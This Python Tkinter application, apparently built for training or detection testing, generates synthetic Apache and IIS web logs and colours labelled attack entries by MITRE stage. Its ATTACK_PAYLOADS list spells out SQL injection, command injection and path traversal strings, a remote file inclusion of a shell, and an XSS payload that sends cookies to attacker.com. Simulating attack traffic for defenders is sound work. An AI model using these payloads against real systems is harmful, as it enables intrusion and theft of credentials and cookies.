import queue
import random
import threading
import time
import tkinter as tk
from datetime import datetime
from tkinter import ttk


class LogGenerator:
    """Generates realistic Apache Combined and IIS W3C Extended logs with injected vulnerabilities."""

    USER_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
        "curl/7.68.0",
        "python-requests/2.31.0",
    ]

    NORMAL_ENDPOINTS = [
        ("GET", "/index.html", 200, 1420),
        ("GET", "/products/catalog", 200, 4820),
        ("POST", "/login.php", 302, 512),
        ("GET", "/static/css/style.css", 200, 2304),
        ("GET", "/static/js/main.js", 200, 12040),
        ("GET", "/about-us", 200, 3100),
        ("GET", "/contact", 200, 1890),
        ("POST", "/api/v1/telemetry", 204, 0),
    ]

    ATTACK_PAYLOADS = [
        # SQL Injection -> Initial Access
        ("GET", "/login.php?user=admin' OR '1'='1&pass=123", "SQL Injection", "Initial Access", 200),
        ("POST", "/api/search?q=1 UNION SELECT username, password FROM users--", "SQL Injection", "Initial Access", 200),
        ("GET", "/item.php?id=-1' UNION ALL SELECT NULL,NULL,VERSION()--", "SQL Injection", "Initial Access", 500),

        # Cross-Site Scripting (XSS) -> Execution
        ("GET", "/search?q=<script>alert('XSS')</script>", "Cross-Site Scripting", "Execution", 200),
        ("POST", "/comments?msg=<img src=x onerror=fetch('http://attacker.com/cookie?c='+document.cookie)>", "Cross-Site Scripting", "Execution", 200),

        # Command Injection -> Execution
        ("POST", "/tools/ping?host=127.0.0.1%3Bwhoami", "Command Injection", "Execution", 200),
        ("GET", "/cgi-bin/status?cmd=cat%20/etc/passwd", "Command Injection", "Execution", 500),

        # Directory Traversal / LFI -> Discovery
        ("GET", "/download.php?file=../../../../etc/passwd", "Directory Traversal", "Discovery", 403),
        ("GET", "/view?page=..\\..\\..\\windows\\win.ini", "Directory Traversal", "Discovery", 200),
        ("GET", "/static/..%2f..%2f..%2fetc%2fshadow", "Directory Traversal", "Discovery", 403),

        # File Inclusion -> Discovery
        ("GET", "/index.php?page=http://malicious.site/shell.txt", "File Inclusion", "Discovery", 500),

        # Privilege Escalation
        ("POST", "/admin/sudo_escalate?user=www-data&priv=root", "Privilege Escalation", "Privilege Escalation", 401),
        ("GET", "/api/v1/debug/token_impersonate?uid=0", "Privilege Escalation", "Privilege Escalation", 200)
    ]

    @staticmethod
    def generate_ip():
        return f"{random.randint(1, 254)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"

    @classmethod
    def generate_entry(cls, server_type, is_vulnerable):
        ip = cls.generate_ip()
        user_agent = random.choice(cls.USER_AGENTS)
        timestamp = datetime.now()

        if is_vulnerable:
            method, uri, attack_type, stage, status_code = random.choice(cls.ATTACK_PAYLOADS)
            bytes_sent = random.randint(300, 1500)
        else:
            method, uri, status_code, bytes_sent = random.choice(cls.NORMAL_ENDPOINTS)
            attack_type, stage = None, None

        if server_type == "Apache":
            # Combined Log Format: %h %l %u %t "%r" %>s %b "%{Referer}i" "%{User-Agent}i"
            time_str = timestamp.strftime("%d/%b/%Y:%H:%M:%S +0000")
            formatted_log = f'{ip} - - [{time_str}] "{method} {uri} HTTP/1.1" {status_code} {bytes_sent} "-" "{user_agent}"'
        else:
            # IIS W3C Format: date time s-ip cs-method cs-uri-stem c-ip cs(User-Agent) sc-status sc-bytes
            date_str = timestamp.strftime("%Y-%m-%d")
            time_str = timestamp.strftime("%H:%M:%S")
            formatted_log = f'{date_str} {time_str} 192.168.1.100 {method} {uri} {ip} {user_agent.replace(" ", "+")} {status_code} {bytes_sent}'

        return {
            "log": formatted_log,
            "is_vulnerable": is_vulnerable,
            "attack_type": attack_type,
            "stage": stage,
            "server": server_type
        }


class SimulationEngine:
    """Thread-safe engine managing event frequency, timing, and log queueing."""

    def __init__(self, log_queue):
        self.log_queue = log_queue
        self.running = False
        self.thread = None

    def start(self, server_type, eps, duration, vulnerable_pct):
        if self.running:
            return
        self.running = True
        self.thread = threading.Thread(
            target=self._run,
            args=(server_type, eps, duration, vulnerable_pct),
            daemon=True
        )
        self.thread.start()

    def stop(self):
        self.running = False

    def _run(self, server_type, eps, duration, vulnerable_pct):
        start_time = time.time()
        vulnerable_ratio = vulnerable_pct / 100.0

        while self.running:
            elapsed = time.time() - start_time
            if elapsed >= duration:
                self.log_queue.put({"type": "COMPLETED"})
                self.running = False
                break

            loop_start = time.time()

            # Emit events calculated per second
            for _ in range(eps):
                if not self.running:
                    break

                is_vuln = random.random() < vulnerable_ratio
                entry = LogGenerator.generate_entry(server_type, is_vuln)
                entry["type"] = "LOG"
                self.log_queue.put(entry)

            # Pace execution precise to 1 second iterations
            time_taken = time.time() - loop_start
            sleep_time = max(0.0, 1.0 - time_taken)
            time.sleep(sleep_time)


class SimulatorApp:
    """Tkinter Application Manager maintaining clean architecture and UI responsiveness."""

    def __init__(self, root_window):
        self.root = root_window
        self.root.title("Vulnerable Traffic Simulator")
        self.root.geometry("1300x780")
        self.root.configure(bg="#1e1e1e")

        self.log_queue = queue.Queue()
        self.engine = SimulationEngine(self.log_queue)

        self.mitre_counts = {
            "Initial Access": 0,
            "Execution": 0,
            "Discovery": 0,
            "Privilege Escalation": 0
        }

        self._build_ui()
        self._check_queue()

    def _build_ui(self):
        # Header Title
        title = tk.Label(
            self.root,
            text="🛡 Vulnerable Traffic Simulator",
            bg="#2b2b2b",
            fg="white",
            font=("Segoe UI", 22, "bold"),
            pady=10
        )
        title.pack(fill="x")

        # Main Split Layout
        main = tk.Frame(self.root, bg="#1e1e1e")
        main.pack(fill="both", expand=True, padx=15, pady=15)

        self.left = tk.Frame(main, bg="#2d2d2d", width=320)
        self.left.pack(side="left", fill="y", padx=(0, 10))

        self.right = tk.Frame(main, bg="#252526")
        self.right.pack(side="right", fill="both", expand=True)

        self._build_left_panel()
        self._build_right_panel()
        self._build_mitre_panel()
        self._build_status_bar()

    def _build_left_panel(self):
        tk.Label(
            self.left, text="Configuration", bg="#2d2d2d", fg="cyan", font=("Segoe UI", 16, "bold")
        ).pack(pady=15)

        # Server Selection
        tk.Label(self.left, text="Server Log Format", bg="#2d2d2d", fg="white").pack(anchor="w", padx=20)
        self.server_combo = ttk.Combobox(self.left, values=["Apache", "IIS"], state="readonly")
        self.server_combo.current(0)
        self.server_combo.pack(fill="x", padx=20, pady=5)

        # EPS Scale
        tk.Label(self.left, text="Events Per Second (EPS)", bg="#2d2d2d", fg="white").pack(anchor="w", padx=20, pady=(10, 0))
        self.eps_scale = tk.Scale(
            self.left, from_=2, to=30, orient="horizontal", bg="#2d2d2d", fg="white", highlightthickness=0
        )
        self.eps_scale.set(10)
        self.eps_scale.pack(fill="x", padx=20)

        # Duration Entry
        tk.Label(self.left, text="Duration (Seconds)", bg="#2d2d2d", fg="white").pack(anchor="w", padx=20, pady=(10, 0))
        self.duration_entry = tk.Entry(self.left, bg="#1e1e1e", fg="white", insertbackground="white")
        self.duration_entry.insert(0, "60")
        self.duration_entry.pack(fill="x", padx=20, pady=5)

        # Vulnerable Traffic % Scale
        tk.Label(self.left, text="Vulnerable Traffic (%)", bg="#2d2d2d", fg="white").pack(anchor="w", padx=20, pady=(10, 0))
        self.vuln_scale = tk.Scale(
            self.left, from_=2.0, to=30.0, resolution=0.5, orient="horizontal", bg="#2d2d2d", fg="white", highlightthickness=0
        )
        self.vuln_scale.set(10.0)
        self.vuln_scale.pack(fill="x", padx=20)

        # Controls
        self.btn_start = tk.Button(
            self.left, text="▶ Start", bg="#2e7d32", fg="white", font=("Segoe UI", 10, "bold"), command=self.start_simulation
        )
        self.btn_start.pack(fill="x", padx=20, pady=(20, 5))

        self.btn_stop = tk.Button(
            self.left, text="■ Stop", bg="#c62828", fg="white", font=("Segoe UI", 10, "bold"), command=self.stop_simulation
        )
        self.btn_stop.pack(fill="x", padx=20, pady=5)

        self.btn_reset = tk.Button(
            self.left, text="🔄 Reset", bg="#424242", fg="white", font=("Segoe UI", 10, "bold"), command=self.reset_simulation
        )
        self.btn_reset.pack(fill="x", padx=20, pady=5)

    def _build_right_panel(self):
        log_title = tk.Label(
            self.right, text="Live Log Stream", bg="#252526", fg="cyan", font=("Segoe UI", 16, "bold")
        )
        log_title.pack(pady=10)

        # Text Widget for Logs with Tag Highlights
        self.logbox = tk.Text(self.right, bg="#111111", fg="#00ff00", font=("Consolas", 10), wrap="none")
        self.logbox.pack(fill="both", expand=True, padx=15, pady=10)

        # Tag Styles for Normal vs Attack Traffic
        self.logbox.tag_config("NORMAL", foreground="#4caf50")
        self.logbox.tag_config("VULN", foreground="#ff5252")

    def _build_mitre_panel(self):
        self.mitre_frame = tk.Frame(self.root, bg="#2d2d2d", height=100)
        self.mitre_frame.pack(fill="x", padx=15, pady=(0, 10))

        tk.Label(
            self.mitre_frame, text="MITRE ATT&CK Stages Summary", bg="#2d2d2d", fg="cyan", font=("Segoe UI", 13, "bold")
        ).pack(pady=(5, 0))

        self.stats_label = tk.Label(
            self.mitre_frame,
            text="",
            bg="#2d2d2d",
            fg="white",
            font=("Segoe UI", 11)
        )
        self.stats_label.pack(pady=5)
        self._update_mitre_display()

    def _build_status_bar(self):
        self.status = tk.Label(
            self.root, text="Status : Idle", anchor="w", bg="#111111", fg="lime", font=("Segoe UI", 10), padx=10, pady=4
        )
        self.status.pack(fill="x")

    def start_simulation(self):
        if self.engine.running:
            return

        try:
            dur = int(self.duration_entry.get())
            if dur <= 0:
                raise ValueError
        except ValueError:
            self.status.config(text="Status : Invalid duration! Enter positive integer.", fg="orange")
            return

        srv = self.server_combo.get()
        eps_val = int(self.eps_scale.get())
        vuln_pct = float(self.vuln_scale.get())

        self.status.config(text=f"Status : Running ({srv} @ {eps_val} EPS)", fg="lime")
        self.engine.start(srv, eps_val, dur, vuln_pct)

    def stop_simulation(self):
        if self.engine.running:
            self.engine.stop()
            self.status.config(text="Status : Stopped", fg="#ff5252")

    def reset_simulation(self):
        self.stop_simulation()
        self.logbox.delete(1.0, tk.END)
        for k in self.mitre_counts:
            self.mitre_counts[k] = 0
        self._update_mitre_display()
        self.status.config(text="Status : Idle", fg="lime")

    def _update_mitre_display(self):
        summary_text = (
            f"Initial Access: {self.mitre_counts['Initial Access']}   |   "
            f"Execution: {self.mitre_counts['Execution']}   |   "
            f"Discovery: {self.mitre_counts['Discovery']}   |   "
            f"Privilege Escalation: {self.mitre_counts['Privilege Escalation']}"
        )
        self.stats_label.config(text=summary_text)

    def _check_queue(self):
        """Processes logs continuously out of the queue on the main GUI thread."""
        while not self.log_queue.empty():
            item = self.log_queue.get()

            if item["type"] == "LOG":
                tag = "VULN" if item["is_vulnerable"] else "NORMAL"
                prefix = f"[{item['stage'] or 'OK'}] " if item["is_vulnerable"] else "[NORMAL] "
                log_line = f"{prefix}{item['log']}\n"

                self.logbox.insert(tk.END, log_line, tag)
                self.logbox.see(tk.END)

                if item["is_vulnerable"] and item["stage"] in self.mitre_counts:
                    self.mitre_counts[item["stage"]] += 1
                    self._update_mitre_display()

            elif item["type"] == "COMPLETED":
                self.status.config(text="Status : Simulation Completed", fg="cyan")

        # Schedule next queue check every 100 milliseconds
        self.root.after(100, self._check_queue)


if __name__ == "__main__":
    root = tk.Tk()
    app = SimulatorApp(root)
    root.mainloop()